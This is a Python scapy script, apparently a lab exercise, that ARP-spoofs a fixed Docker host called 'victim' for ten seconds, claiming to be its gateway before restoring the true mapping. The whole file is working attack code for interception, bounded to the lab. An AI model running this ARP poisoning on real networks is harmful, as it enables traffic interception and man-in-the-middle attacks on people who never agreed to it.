"""Lab only: tell the victim for 10 s that we are its gateway, then undo it. The target is fixed on purpose."""

import socket
import time
from ipaddress import ip_interface

from scapy.all import ARP, ICMP, IP, Ether, conf, get_if_addr, get_if_hwaddr, getmacbyip, sendp

victim = socket.gethostbyname("victim")
# Docker gives the lab network's first address to its gateway.
gateway = str(ip_interface(f"{get_if_addr('eth0')}/16").network[1])
victim_mac, gateway_mac = getmacbyip(victim), getmacbyip(gateway)
to_victim = Ether(dst=victim_mac)
conf.verb = 0

# A ping that seems to come from the gateway makes the victim look up the real gateway first.
sendp(to_victim / IP(src=gateway, dst=victim) / ICMP(), iface="eth0")
time.sleep(2)
print(f"{gateway} is really {gateway_mac}; claiming it as {get_if_hwaddr('eth0')}", flush=True)
for _ in range(10):
    sendp(to_victim / ARP(op=2, psrc=gateway, pdst=victim, hwdst=victim_mac), iface="eth0")
    time.sleep(1)
sendp(to_victim / ARP(op=2, psrc=gateway, hwsrc=gateway_mac, pdst=victim, hwdst=victim_mac), iface="eth0")
print("restored")
